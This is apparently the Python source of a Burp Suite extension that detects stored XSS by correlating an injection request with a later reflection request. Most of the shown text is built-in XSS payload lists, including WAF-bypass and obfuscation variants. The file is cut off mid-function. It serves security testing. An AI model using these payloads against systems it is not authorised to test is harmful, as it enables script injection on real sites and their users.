# -*- coding: utf-8 -*-
#
# Inject Reflect Finder - Stored (persistent) XSS correlation tool for Burp Suite
# ------------------------------------------------------------------------------
# Confirms stored XSS by correlating TWO requests: an INJECTION request that
# plants a canary/payload, and a REFLECTION request whose response is searched
# for that canary. Reports whether it surfaced, in what encoding, and in which
# HTML context.
#
# LOAD (legacy Extender API, Jython / Python 2.7): set the Jython standalone JAR
# in Extender -> Options, then add this file via Extender -> Extensions -> Add
# (Extension type: Python).
#
# USE: right-click a request -> "Send to Inject Reflect Finder" (Injection then
# Reflection slot), mark the injection spot with "Add CANARY", click "Send
# sequence", and read the verdict/encoding/context in the results table
# (double-click a row to reload its requests/responses into the editors).
#
# Single self-contained Jython file. No external packages. No Montoya.

import threading
import random
import string
import time
import jarray

from burp import (IBurpExtender, ITab, IContextMenuFactory,
                  IMessageEditorController, IScanIssue, IHttpRequestResponse)

from java.awt import (BorderLayout, Dimension, FlowLayout, GridLayout, Toolkit,
                      Color, Font)
from java.awt.datatransfer import StringSelection
from java.awt.event import MouseAdapter, FocusAdapter, ActionListener
from java.lang import Runnable
from java.net import URL
from java.util import ArrayList

from javax.swing import (JPanel, JSplitPane, JButton, JTextField, JLabel,
                         JTable, JScrollPane, JSpinner, SpinnerNumberModel,
                         JMenuItem, SwingUtilities, BorderFactory, JOptionPane,
                         Timer, JCheckBox, JFileChooser, JComboBox)
from javax.swing.table import DefaultTableModel


# Injection-request POSITION markers. §CANARY§ marks the tracked injection
# point (bare token when the wordlist is off, filled payload when on). §PAYLOAD§
# is a backward-compatible alias. The section sign ("\u00a7") may arrive
# ISO-8859-1 (0xA7) or UTF-8 (0xC2 0xA7) encoded, so both are accepted, plus a
# plain ASCII alternative ({{...}}).
CANARY_SLOTS = [u"\u00a7CANARY\u00a7", u"\u00c2\u00a7CANARY\u00c2\u00a7",
                u"{{CANARY}}"]
PAYLOAD_SLOTS = [u"\u00a7PAYLOAD\u00a7", u"\u00c2\u00a7PAYLOAD\u00c2\u00a7",
                 u"{{PAYLOAD}}"]
# Every accepted injection-position marker (for "is a marker present?" checks).
PLACEHOLDERS = CANARY_SLOTS + PAYLOAD_SLOTS
# In-payload token slots: the per-send token replaces these INSIDE a payload
# string; if a payload has none, the token is appended so it can be correlated.
PAYLOAD_MARKERS = [u"{{CANARY}}", u"\u00a7CANARY\u00a7",
                   u"\u00c2\u00a7CANARY\u00c2\u00a7"]
# Built-in XSS wordlists on two axes: injection LOCATION/context (body,
# attribute, <script>, URL, form) and EVASION (filter/WAF-bypass variants that
# layer onto any context). Each payload embeds the canary via {{CANARY}}.
# Injected into HTML text/body context (the value needs its own element/tag).
PAYLOADS_HTML_BODY = [
    u"<script>alert('{{CANARY}}')</script>",
    u"<img src=x onerror=alert('{{CANARY}}')>",
    u"<svg onload=alert('{{CANARY}}')>",
    u"<svg/onload=alert('{{CANARY}}')>",
    u"<svg><script>alert('{{CANARY}}')</script></svg>",
    u"<body onload=alert('{{CANARY}}')>",
    u"<iframe src=\"javascript:alert('{{CANARY}}')\"></iframe>",
    u"<details open ontoggle=alert('{{CANARY}}')>",
    u"<marquee onstart=alert('{{CANARY}}')>",
    u"<video><source onerror=alert('{{CANARY}}')></video>",
    u"<audio src=x onerror=alert('{{CANARY}}')>",
    u"<input autofocus onfocus=alert('{{CANARY}}')>",
    u"<select autofocus onfocus=alert('{{CANARY}}')>",
    u"<keygen autofocus onfocus=alert('{{CANARY}}')>",
    u"<a href=\"javascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<svg><animate onbegin=alert('{{CANARY}}') attributeName=x dur=1s></svg>",
    u"<svg><set attributeName=x onbegin=alert('{{CANARY}}')></svg>",
]
# Value reflected inside an HTML tag ATTRIBUTE - break out of the quotes/tag.
PAYLOADS_ATTRIBUTE = [
    u"\"><script>alert('{{CANARY}}')</script>",
    u"'><script>alert('{{CANARY}}')</script>",
    u"\"><img src=x onerror=alert('{{CANARY}}')>",
    u"'><img src=x onerror=alert('{{CANARY}}')>",
    u"\"><svg onload=alert('{{CANARY}}')>",
    u"\"><svg onload=alert('{{CANARY}}')//",
    u"\" autofocus onfocus=alert('{{CANARY}}') x=\"",
    u"' autofocus onfocus=alert('{{CANARY}}') x='",
    u"\"onmouseover=\"alert('{{CANARY}}')",
    u"' onmouseover='alert('{{CANARY}}')",
    u"\" onfocus=alert('{{CANARY}}') autofocus=\"",
    u"\"><img src=1 href=1 onerror=\"alert('{{CANARY}}')\"/>",
    u"'-alert('{{CANARY}}')-'",
    u"autofocus onfocus=alert('{{CANARY}}')",
]
# Value reflected inside a <script> block or an existing JS string.
PAYLOADS_SCRIPT = [
    u"</script><script>alert('{{CANARY}}')</script>",
    u"';alert('{{CANARY}}')//",
    u"\";alert('{{CANARY}}')//",
    u"'-alert('{{CANARY}}')-'",
    u"\"-alert('{{CANARY}}')-\"",
    u"</script><img src=x onerror=alert('{{CANARY}}')>",
    u"<script>alert('{{CANARY}}')</script>",
]
# Value reflected in a URL / href / src / action (javascript: & data: URIs).
PAYLOADS_URL = [
    u"javascript:alert('{{CANARY}}')",
    u"javascript:alert(`{{CANARY}}`)",
    u"<a href=\"javascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<iframe src=\"javascript:alert('{{CANARY}}')\"></iframe>",
    u"<object data=\"javascript:alert('{{CANARY}}')\"></object>",
    u"<embed src=\"javascript:alert('{{CANARY}}')\">",
    u"<base href=\"javascript:alert('{{CANARY}}')//\">",
    u"<iframe src=\"data:text/html,<script>alert('{{CANARY}}')</script>\"></iframe>",
    u"data:text/html,<script>alert('{{CANARY}}')</script>",
]
# Value reflected inside form containers - close the field/container first.
PAYLOADS_FORM = [
    u"</textarea><script>alert('{{CANARY}}')</script>",
    u"</textarea><img src=x onerror=alert('{{CANARY}}')>",
    u"</title><script>alert('{{CANARY}}')</script>",
    u"</style><script>alert('{{CANARY}}')</script>",
    u"</noscript><script>alert('{{CANARY}}')</script>",
    u"</option></select><script>alert('{{CANARY}}')</script>",
    u"<textarea autofocus onfocus=alert('{{CANARY}}')>",
    u"<input autofocus onfocus=alert('{{CANARY}}')>",
    u"<select autofocus onfocus=alert('{{CANARY}}')>",
    u"<form action=\"javascript:alert('{{CANARY}}')\"><input type=submit></form>",
    u"<button formaction=\"javascript:alert('{{CANARY}}')\">{{CANARY}}</button>",
    u"<isindex type=image src=1 onerror=alert('{{CANARY}}')>",
]
# EVASION / WAF-bypass variants: per-context bypass sets (case juggling,
# tag/keyword nesting, whitespace tricks, entity & URL encoding, obfuscated JS,
# malformed markup, null bytes, polyglots) layered onto the chosen context.
# Evasion in HTML body / text context (tag-injection bypasses).
EVASION_HTML_BODY = [
    u"<ScRiPt>alert('{{CANARY}}')</sCrIpT>",
    u"<IMG SRC=x OnErRoR=alert('{{CANARY}}')>",
    u"<SvG OnLoAd=alert('{{CANARY}}')>",
    u"<SCRIPT>alert('{{CANARY}}')</SCRIPT>",
    u"<scr<script>ipt>alert('{{CANARY}}')</scr</script>ipt>",
    u"<scrscriptipt>alert('{{CANARY}}')</scrscriptipt>",
    u"<<script>alert('{{CANARY}}')</script>",
    u"<img sr<script>c=x onerror=alert('{{CANARY}}')>",
    u"<svg on<x>load=alert('{{CANARY}}')>",
    u"<svg\tonload=alert('{{CANARY}}')>",
    u"<svg\nonload=alert('{{CANARY}}')>",
    u"<svg\x0conload=alert('{{CANARY}}')>",
    u"<img/src=x/onerror=alert('{{CANARY}}')>",
    u"<svg//onload=alert('{{CANARY}}')>",
    u"<img\tsrc=x\tonerror=alert('{{CANARY}}')>",
    u"<svg onload=alert&lpar;'{{CANARY}}'&rpar;>",
    u"<img src=x onerror=\"alert&#40;'{{CANARY}}'&#41;\">",
    u"<img src=x onerror=\"&#97;lert('{{CANARY}}')\">",
    u"<img src=x onerror=\"&#x61;lert('{{CANARY}}')\">",
    u"%3Cscript%3Ealert('{{CANARY}}')%3C/script%3E",
    u"%3Cimg%20src=x%20onerror=alert('{{CANARY}}')%3E",
    u"%253Cscript%253Ealert('{{CANARY}}')%253C/script%253E",
    u"<img src=x onerror=alert`{{CANARY}}`>",
    u"<img src=x onerror=alert('{{CANARY}}')//",
    u"<img \"\"\"><script>alert('{{CANARY}}')</script>",
    u"<img src=`x`onerror=alert('{{CANARY}}')>",
    u"<scri\x00pt>alert('{{CANARY}}')</script>",
    u"<img src=x onerror=alert('{{CANARY}}')\x00>",
    u"<!--><script>alert('{{CANARY}}')</script>",
    u"<style>@import'javascript:alert(\"{{CANARY}}\")';</style>",
    u"<div style=\"background:url(javascript:alert('{{CANARY}}'))\">{{CANARY}}</div>",
]
# Evasion in tag-attribute context (breakout combined with a bypass).
EVASION_ATTRIBUTE = [
    u"\"><SvG/OnLoAd=alert('{{CANARY}}')>",
    u"\"><ScRiPt>alert('{{CANARY}}')</sCrIpT>",
    u"\"><img src=x onerror=\"alert&#40;'{{CANARY}}'&#41;\">",
    u"\"><svg/onload=alert('{{CANARY}}')//",
    u"\"><img/src=x/onerror=alert('{{CANARY}}')>",
    u"\" onfocus=alert&#40;'{{CANARY}}'&#41; autofocus=\"",
    u"\"><svg\tonload=alert('{{CANARY}}')>",
    u"'\"><img src=x onerror=alert('{{CANARY}}')><svg/onload=alert('{{CANARY}}')>",
    u"'\"><svg/onload=alert('{{CANARY}}')><plaintext/onmouseover=alert('{{CANARY}}')>",
]
# Evasion in <script> / JS-string context (obfuscated calls, no-paren, concat).
EVASION_SCRIPT = [
    u"<ScRiPt>alert('{{CANARY}}')</sCrIpT>",
    u"<script>alert`{{CANARY}}`</script>",
    u"<script>window['al'+'ert'](`{{CANARY}}`)</script>",
    u"<script>top['al\\u0065rt'](`{{CANARY}}`)</script>",
    u"<script>eval('aler'+'t(`{{CANARY}}`)')</script>",
    u"<script>setTimeout('alert(`{{CANARY}}`)')</script>",
    u"<script>Function('alert(`{{CANARY}}`)')()</script>",
    u"<script>eval(String.fromCharCode(97,108,101,114,116)+'(`{{CANARY}}`)')</script>",
    u"<script>[].constructor.constructor('alert(`{{CANARY}}`)')()</script>",
    u"<script>/*{{CANARY}}*/alert('{{CANARY}}')</script>",
    u"';eval('aler'+'t(`{{CANARY}}`)')//",
    u"';top['al\\u0065rt'](`{{CANARY}}`)//",
]
# Evasion in URL / protocol context (case + entity/hex/decimal-encoded scheme).
EVASION_URL = [
    u"JaVaScRiPt:alert('{{CANARY}}')",
    u"<a href=\"javascript&#58;alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a href=\"javascript&colon;alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a href=\"j&#97;v&#97;script:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a href=\"jav&#x09;ascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a href=\"jav&#x0A;ascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a href=\"&#0000106avascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<a hr<x>ef=\"javascript:alert('{{CANARY}}')\">{{CANARY}}</a>",
    u"<iframe src=\"javascript:alert&#40;'{{CANARY}}'&#41;\"></iframe>",
    u"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('{{CANARY}}') )//",
]
# Evasion in form-field context (close the container, then a bypass vector).
EVASION_FORM = [
    u"</textarea><SvG/OnLoAd=alert('{{CANARY}}')>",
    u"</textarea><img src=x onerror=\"alert&#40;'{{CANARY}}'&#41;\">",
    u"</textarea><scr<script>ipt>alert('{{CANARY}}')</scr</script>ipt>",
    u"</noscript><svg//onload=alert('{{CANARY}}')>",
    u"</style><svg\tonload=alert('{{CANARY}}')>",
    u"</title><img src=x onerror=alert('{{CANARY}}')//",
]


def _dedupe_payloads(*groups):
    """Concatenate payload groups preserving order and dropping duplicates."""
    seen = set()
    out = []
    for group in groups:
        for payload in group:
            if payload not in seen:
                seen.add(payload)
                out.append(payload)
    return out


# Combined "All contexts" sets (deduplicated, order preserved).
STANDARD_ALL = _dedupe_payloads(PAYLOADS_HTML_BODY, PAYLOADS_ATTRIBUTE,
                                PAYLOADS_SCRIPT, PAYLOADS_URL, PAYLOADS_FORM)
EVASION_ALL = _dedupe_payloads(EVASION_HTML_BODY, EVASION_ATTRIBUTE,
                               EVASION_SCRIPT, EVASION_URL, EVASION_FORM)
# Injection contexts shown in the selector, each as (label, standard, evasion).
# The "Evasion / WAF bypass" toggle appends the evasion set to the standard one.
PAYLOAD_CONTEXTS = [
    (u"All contexts", STANDARD_ALL, EVASION_ALL),
    (u"HTML body / text", PAYLOADS_HTML_BODY, EVASION_HTML_BODY),
    (u"Tag attribute", PAYLOADS_ATTRIBUTE, EVASION_ATTRIBUTE),
    (u"Script / JS string", PAYLOADS_SCRIPT, EVASION_SCRIPT),
    (u"URL / href / src", PAYLOADS_URL, EVASION_URL),
    (u"Form field", PAYLOADS_FORM, EVASION_FORM),
]
# Combo-box label prefix used for a user-loaded wordlist file.
CUSTOM_WORDLIST_PREFIX = u"Custom file: "
# Payload-mode options: how the standard vs evasion sets are combined.
PAYLOAD_MODE_STANDARD = u"Standard"
PAYLOAD_MODE_EVASION = u"Evasion / WAF bypass"
PAYLOAD_MODE_BOTH = u"Standard + Evasion"
PAYLOAD_MODES = [PAYLOAD_MODE_STANDARD, PAYLOAD_MODE_EVASION, PAYLOAD_MODE_BOTH]


def run_later(fn):
    """Marshal a Python callable onto the Swing EDT."""
    SwingUtilities.invokeLater(_RunnableWrapper(fn))


class _RunnableWrapper(Runnable):
    def __init__(self, fn):
        self._fn = fn

    def run(self):
        self._fn()


class _ReadOnlyTableModel(DefaultTableModel):
    def isCellEditable(self, row, col):
        return False


class _DoubleClickListener(MouseAdapter):
    def __init__(self, callback):
        self._callback = callback

    def mouseClicked(self, event):
        if event.getClickCount() == 2:
            self._callback()


class _UrlSync(FocusAdapter, ActionListener):
    """Fires when a URL field is committed (Enter pressed or focus lost)."""
    def __init__(self, callback):
        self._callback = callback

    def focusLost(self, event):
        self._callback()

    def actionPerformed(self, event):
        self._callback()


class _ActionRunner(ActionListener):
    def __init__(self, callback):
        self._callback = callback

    def actionPerformed(self, event):
        self._callback()


class _ReflectionIssue(IScanIssue):
    """Custom Scanner issue raised when the canary surfaces in the reflection."""
    def __init__(self, url, service, messages, name, severity, confidence,
                 detail, background, remediation):
        self._url = url
        self._service = service
        self._messages = messages
        self._name = name
        self._severity = severity
        self._confidence = confidence
        self._detail = detail
        self._background = background
        self._remediation = remediation

    def getUrl(self):
        return self._url

    def getIssueName(self):
        return self._name

    def getIssueType(self):
        return 0x08000000  # extension-generated issue type

    def getSeverity(self):
        return self._severity

    def getConfidence(self):
        return self._confidence

    def getIssueBackground(self):
        return self._background

    def getRemediationBackground(self):
        return self._remediation

    def getIssueDetail(self):
        return self._detail

    def getRemediationDetail(self):
        return None

    def getHttpMessages(self):
        return self._messages

    def getHttpService(self):
        return self._service


class _EditorController(IMessageEditorController):
    """Minimal per-panel controller backing that panel's two editors."""
    def __init__(self):
        self._service = None
        self._request = None
        self._response = None

    def set_state(self, service, request, response):
        self._service = service
        self._request = request
        self._response = response

    def getHttpService(self):
        return self._service

    def getRequest(self):
        return self._request

    def getResponse(self):
        return self._response


class BurpExtender(IBurpExtender, ITab, IContextMenuFactory):

    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers = callbacks.getHelpers()
        callbacks.setExtensionName("Inject Reflect Finder")

        self._running = False
        self._cancelled = False
        self._current_token = self._gen_token()
        self._last_inj_send_str = u""  # last sent injection (for refl-only analysis)
        self._payloads = list(STANDARD_ALL)  # matches default UI (All, no evasion)
        self._custom_payloads = None   # payloads loaded from a user file (if any)
        self._custom_label = None      # display label for the loaded file
        self._suppress_combo = False   # guard against programmatic combo events
        self._runs = []  # parallel to table rows; holds full per-run data
        # Identity keys of scan issues already raised, so a wordlist run that
        # confirms the same sink with 20 payloads emits ONE issue, not 20.
        self._issue_keys = set()

        self._build_ui()
        self._load_settings()

        callbacks.addSuiteTab(self)
        callbacks.registerContextMenuFactory(self)

    def getTabCaption(self):
        return "Inject Reflect Finder"

    def getUiComponent(self):
        return self._root

    def _build_ui(self):
        cb = self._callbacks

        self._inj_ctrl = _EditorController()
        self._refl_ctrl = _EditorController()

        # Left (injection) panel ------------------------------------------------
        self._inj_url = JTextField("", 40)
        self._inj_req_editor = cb.createMessageEditor(self._inj_ctrl, True)
        self._inj_resp_editor = cb.createMessageEditor(self._inj_ctrl, False)
        inj_marker_buttons = [
            (u"Add \u00a7CANARY\u00a7",
             u"<html>Insert the <b>\u00a7CANARY\u00a7</b> marker at the cursor "
             u"(or around the selected text) - like Burp Intruder's 'Add \u00a7'."
             u"<br>This is the one position the tool tracks. <b>What gets "
             u"injected there is decided by the controls below:</b><br>"
             u"&bull; wordlist OFF \u2192 a bare unique canary token (tests if "
             u"raw input reflects).<br>"
             u"&bull; wordlist ON \u2192 each XSS payload (Standard / Evasion), "
             u"with the canary embedded, one request per payload.</html>",
             self._on_insert_canary_marker),
        ]
        left = self._make_side_panel("Injection",
                                     self._inj_url,
                                     self._inj_req_editor,
                                     self._inj_resp_editor,
                                     self._on_inject_click,
                                     marker_buttons=inj_marker_buttons)

        # Right (reflection) panel ---------------------------------------------
        self._refl_url = JTextField("", 40)
        self._refl_req_editor = cb.createMessageEditor(self._refl_ctrl, True)
        self._refl_resp_editor = cb.createMessageEditor(self._refl_ctrl, False)
        right = self._make_side_panel("Reflection",
                                      self._refl_url,
                                      self._refl_req_editor,
                                      self._refl_resp_editor,
                                      self._on_reflect_click)

        # Keep the URL field and the request in sync: committing a URL (Enter or
        # focus lost) rewrites the request line + Host header to match it.
        self._inj_last_url = u""
        self._refl_last_url = u""
        inj_sync = _UrlSync(lambda: self._sync_url_to_request("inj"))
        self._inj_url.addActionListener(inj_sync)
        self._inj_url.addFocusListener(inj_sync)
        refl_sync = _UrlSync(lambda: self._sync_url_to_request("refl"))
        self._refl_url.addActionListener(refl_sync)
        self._refl_url.addFocusListener(refl_sync)

        # Burp's message editor exposes no change event, so poll it: when the
        # request is edited/pasted, derive the URL from it (request -> URL).
        self._inj_last_req_seen = u""
        self._refl_last_req_seen = u""
        self._sync_timer = Timer(500, _ActionRunner(self._poll_editors))
        self._sync_timer.setRepeats(True)
        self._sync_timer.start()

        editors_split = JSplitPane(JSplitPane.HORIZONTAL_SPLIT, left, right)
        editors_split.setResizeWeight(0.5)

        bottom = self._make_bottom_bar()

        main_split = JSplitPane(JSplitPane.VERTICAL_SPLIT, editors_split, bottom)
        main_split.setResizeWeight(0.68)

        self._root = JPanel(BorderLayout())
        self._root.add(main_split, BorderLayout.CENTER)

        # Initialise editors with empty content so getMessage() is safe.
        empty = self._helpers.stringToBytes("")
        self._inj_req_editor.setMessage(empty, True)
        self._inj_resp_editor.setMessage(empty, False)
        self._refl_req_editor.setMessage(empty, True)
        self._refl_resp_editor.setMessage(empty, False)

        try:
            cb.customizeUiComponent(self._root)
        except:
            pass

    def _make_side_panel(self, title, url_field, req_editor, resp_editor,
                         send_handler, marker_buttons=None):
        panel = JPanel(BorderLayout(4, 4))
        panel.setBorder(BorderFactory.createTitledBorder(title))

        # Burp Repeater layout: Send button at top-left, target URL to its right.
        top = JPanel(BorderLayout(6, 4))
        send_btn = JButton("Send", actionPerformed=send_handler)
        self._style_send_button(send_btn)
        url_field.setToolTipText("Target URL (scheme://host:port/path) - "
                                 "editing this rewrites the request line and "
                                 "Host header")
        top.add(send_btn, BorderLayout.WEST)
        top.add(url_field, BorderLayout.CENTER)

        # Burp-Intruder-style position button(s): drop a marker at the selection
        # or caret to mark where the payload / canary is injected.
        if marker_buttons:
            east = JPanel(FlowLayout(FlowLayout.LEFT, 4, 0))
            for label, tooltip, handler in marker_buttons:
                btn = JButton(label, actionPerformed=handler)
                btn.setToolTipText(tooltip)
                east.add(btn)
            top.add(east, BorderLayout.EAST)

        panel.add(top, BorderLayout.NORTH)

        # Equal preferred sizes open the vertical split ~50/50 (Repeater-style).
        req_comp = req_editor.getComponent()
        resp_comp = resp_editor.getComponent()
        req_comp.setPreferredSize(Dimension(450, 260))
        resp_comp.setPreferredSize(Dimension(450, 260))

        req_resp = JSplitPane(JSplitPane.VERTICAL_SPLIT, req_comp, resp_comp)
        req_resp.setResizeWeight(0.5)
        req_resp.setOneTouchExpandable(True)
        panel.add(req_resp, BorderLayout.CENTER)
        return panel

    def _style_send_button(self, btn):
        """Give a button the Burp Repeater 'Send' look (orange, bold)."""
        try:
            btn.setBackground(Color(255, 102, 51))  # Burp orange (#FF6633)
            btn.setForeground(Color.WHITE)
            btn.setOpaque(True)
            btn.setBorderPainted(False)
            btn.setFocusPainted(False)
            btn.setFont(btn.getFont().deriveFont(Font.BOLD))
            btn.setPreferredSize(Dimension(90, 30))
        except:
            pass

    def _make_bottom_bar(self):
        bar = JPanel(BorderLayout(4, 4))

        # Two rows so nothing gets clipped: a single FlowLayout row in
        # BorderLayout.NORTH would wrap overflow onto an invisible second line.
        row1 = JPanel(FlowLayout(FlowLayout.LEFT, 8, 4))
        row2 = JPanel(FlowLayout(FlowLayout.LEFT, 8, 4))

        self._send_btn = JButton("Send sequence",
                                 actionPerformed=self._on_send_click)
        self._style_send_button(self._send_btn)
        self._send_btn.setPreferredSize(Dimension(130, 30))
        row1.add(self._send_btn)

        row1.add(JLabel("Canary:"))
        self._token_field = JTextField(self._current_token, 12)
        self._token_field.setEditable(False)
        row1.add(self._token_field)

        row1.add(JButton("Copy", actionPerformed=self._copy_token))
        row1.add(JButton("New token", actionPerformed=self._new_token))

        row1.add(JLabel("Delay (ms):"))
        self._delay_spinner = JSpinner(SpinnerNumberModel(0, 0, 600000, 100))
        self._delay_spinner.setPreferredSize(Dimension(80, 24))
        row1.add(self._delay_spinner)

        row1.add(JLabel("Reflection retries:"))
        self._retry_spinner = JSpinner(SpinnerNumberModel(1, 1, 50, 1))
        self._retry_spinner.setPreferredSize(Dimension(60, 24))
        row1.add(self._retry_spinner)

        self._report_cb = JCheckBox("Report issues", True)
        self._report_cb.setToolTipText("Raise a Burp Scanner issue (Target -> "
                                       "Issues) whenever a reflection is found")
        row1.add(self._report_cb)

        clear_btn = JButton("Clear all", actionPerformed=self._on_clear_all)
        clear_btn.setToolTipText("Clear the injection and reflection URLs, "
                                 "requests and responses, empty the results "
                                 "table, and wipe the extension's saved "
                                 "request/URL cache")
        row1.add(clear_btn)

        self._wordlist_cb = JCheckBox("Use payload wordlist", False)
        self._wordlist_cb.setToolTipText(u"On 'Send sequence', inject every "
                                         u"payload in the wordlist at the "
                                         u"\u00a7CANARY\u00a7 marker, one request "
                                         u"each")
        row2.add(self._wordlist_cb)

        row2.add(JLabel("Context:"))
        self._wordlist_combo = JComboBox(
            [ctx[0] for ctx in PAYLOAD_CONTEXTS])
        self._wordlist_combo.setToolTipText("Choose a built-in payload set by "
                                            "injection location/context (or load "
                                            "a custom file)")
        self._wordlist_combo.addActionListener(
            _ActionRunner(self._recompute_payloads))
        row2.add(self._wordlist_combo)

        row2.add(JLabel("Payloads:"))
        self._payload_mode_combo = JComboBox(list(PAYLOAD_MODES))
        self._payload_mode_combo.setToolTipText(
            "<html><b>Standard</b> - plain vectors for the context only.<br>"
            "<b>Evasion / WAF bypass</b> - only the filter/WAF-bypass variants "
            "(case, nesting, whitespace, entity/URL encoding, obfuscated JS, "
            "polyglots) for the context - fewest requests when you only need "
            "bypasses.<br><b>Standard + Evasion</b> - both sets combined "
            "(deduplicated).</html>")
        self._payload_mode_combo.addActionListener(
            _ActionRunner(self._recompute_payloads))
        row2.add(self._payload_mode_combo)

        self._stop_first_cb = JCheckBox("Stop on first hit", False)
        self._stop_first_cb.setToolTipText("In a wordlist run, stop sending "
                                           "further payloads once a reflection is "
                                           "confirmed - saves requests")
        row2.add(self._stop_first_cb)

        self._smart_probe_cb = JCheckBox("Smart probe (prune)", False)
        self._smart_probe_cb.setToolTipText(
            "<html>Before a wordlist run, send <b>one</b> fingerprint request that "
            "tests which special characters (<code>&lt; &gt; \" ' ` ( ) / ; =</code>) "
            "survive at the injection point, then skip payloads that can't work "
            "there.<br>Turns dozens of doomed requests into a handful - most "
            "effective with Evasion / WAF-bypass payloads.</html>")
        row2.add(self._smart_probe_cb)

        self._wordlist_label = JLabel("(%d payloads)" % len(self._payloads))
        row2.add(self._wordlist_label)
        row2.add(JButton("Load wordlist...",
                        actionPerformed=self._load_wordlist))
        row2.add(JButton("Reset payloads",
                        actionPerformed=self._reset_payloads))

        controls = JPanel(GridLayout(0, 1))
        controls.add(row1)
        controls.add(row2)

        bar.add(controls, BorderLayout.NORTH)

        self._status_label = JLabel("Status: idle")
        self._status_label.setBorder(BorderFactory.createEmptyBorder(2, 6, 2, 6))

        columns = ["Time", "Token", "Payload", "Inj status", "Refl status",
                   "Verdict / encoding", "Context"]
        self._table_model = _ReadOnlyTableModel(columns, 0)
        self._table = JTable(self._table_model)
        self._table.addMouseListener(
            _DoubleClickListener(self._on_row_double_click))
        table_scroll = JScrollPane(self._table)

        center = JPanel(BorderLayout())
        center.add(self._status_label, BorderLayout.NORTH)
        center.add(table_scroll, BorderLayout.CENTER)
        bar.add(center, BorderLayout.CENTER)
        return bar

    def createMenuItems(self, invocation):
        messages = invocation.getSelectedMessages()
        if messages is None or len(messages) == 0:
            return None
        message = messages[0]
        menu = ArrayList()
        menu.add(JMenuItem(
            "Send to Inject Reflect Finder -> Injection slot",
            actionPerformed=lambda e, m=message: self._load_from_message(m, "inj")))
        menu.add(JMenuItem(
            "Send to Inject Reflect Finder -> Reflection slot",
            actionPerformed=lambda e, m=message: self._load_from_message(m, "refl")))
        return menu

    def _load_from_message(self, message, slot):
        try:
            service = message.getHttpService()
            request = message.getRequest()
            url = self._helpers.analyzeRequest(message).getUrl().toString()
        except:
            return

        empty = self._helpers.stringToBytes("")

        def apply_state():
            if slot == "inj":
                self._inj_url.setText(url)
                self._inj_last_url = url
                self._inj_req_editor.setMessage(request, True)
                self._inj_resp_editor.setMessage(empty, False)
                self._inj_ctrl.set_state(service, request, None)
            else:
                self._refl_url.setText(url)
                self._refl_last_url = url
                self._refl_req_editor.setMessage(request, True)
                self._refl_resp_editor.setMessage(empty, False)
                self._refl_ctrl.set_state(service, request, None)
            self._mark_req_seen(slot, request)
            self._set_status("loaded request into %s slot" %
                             ("injection" if slot == "inj" else "reflection"))

        run_later(apply_state)

    def _copy_token(self, event):
        selection = StringSelection(self._current_token)
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(selection, None)
        self._set_status("canary token copied to clipboard")

    def _new_token(self, event):
        self._current_token = self._gen_token()
        self._token_field.setText(self._current_token)
        self._set_status("generated new canary token")

    def _on_insert_canary_marker(self, event):
        self._insert_marker(CANARY_SLOTS[0])   # u"\u00a7CANARY\u00a7"

    def _insert_marker(self, marker):
        """Insert an injection-position marker (Burp Intruder 'Add §' style):
        replace the selection, or insert at the caret / end of the request."""
        req = self._inj_req_editor.getMessage()
        if req is None:
            req = self._helpers.stringToBytes("")
        text = self._helpers.bytesToString(req)

        start = end = len(text)
        try:
            bounds = self._inj_req_editor.getSelectionBounds()
            if bounds is not None and len(bounds) == 2:
                start, end = int(bounds[0]), int(bounds[1])
                if start < 0 or end > len(text) or start > end:
                    start = end = len(text)
        except:
            start = end = len(text)

        new_text = text[:start] + marker + text[end:]
        new_bytes = self._helpers.stringToBytes(new_text)
        self._inj_req_editor.setMessage(new_bytes, True)
        self._mark_req_seen("inj", new_bytes)
        self._set_status(u"inserted %s marker in injection request" % marker)

    def _add_to_sitemap(self, rr):
        """Add a request/response to Burp's Target site map (best-effort)."""
        if rr is None:
            return
        try:
            self._callbacks.addToSiteMap(rr)
        except:
            pass

    def _recompute_payloads(self):
        """Rebuild the active payload set from the selected context + payload mode
        (or the loaded custom file). Called when any of those controls change."""
        if self._suppress_combo:
            return
        item = self._wordlist_combo.getSelectedItem()
        if item is None:
            return
        item = u"" + item
        if item.startswith(CUSTOM_WORDLIST_PREFIX):
            if self._custom_payloads:
                self._payloads = list(self._custom_payloads)
            self._wordlist_label.setText("(%d payloads)" % len(self._payloads))
            self._set_status("wordlist: %s (%d payloads)"
                             % (item, len(self._payloads)))
            return
        mode = self._payload_mode_combo.getSelectedItem()
        mode = u"" + mode if mode is not None else PAYLOAD_MODE_STANDARD
        for name, standard, evasion in PAYLOAD_CONTEXTS:
            if name == item:
                if mode == PAYLOAD_MODE_EVASION:
                    self._payloads = list(evasion)
                elif mode == PAYLOAD_MODE_BOTH:
                    self._payloads = _dedupe_payloads(standard, evasion)
                else:  # PAYLOAD_MODE_STANDARD
                    self._payloads = list(standard)
                break
        self._wordlist_label.setText("(%d payloads)" % len(self._payloads))
        self._set_status("context: %s | %s (%d payloads)"
                         % (item, mode, len(self._payloads)))

    def _remove_custom_combo_items(self):
        """Drop any 'Custom file: ...' entries from the context combo box."""
        for i in range(self._wordlist_combo.getItemCount() - 1, -1, -1):
            existing = self._wordlist_combo.getItemAt(i)
            if existing is not None and \
                    (u"" + existing).startswith(CUSTOM_WORDLIST_PREFIX):
                self._wordlist_combo.removeItemAt(i)

    def _set_custom_combo_item(self, label):
        """Add (or replace) the 'Custom file: ...' entry and select it."""
        self._suppress_combo = True
        try:
            self._remove_custom_combo_items()
            self._wordlist_combo.addItem(label)
            self._wordlist_combo.setSelectedItem(label)
        finally:
            self._suppress_combo = False

    def _load_wordlist(self, event):
        chooser = JFileChooser()
        chooser.setDialogTitle("Select XSS payload wordlist (one payload per line)")
        if chooser.showOpenDialog(self._root) != JFileChooser.APPROVE_OPTION:
            return
        path = chooser.getSelectedFile().getAbsolutePath()
        try:
            payloads = self._read_wordlist(path)
        except Exception as ex:
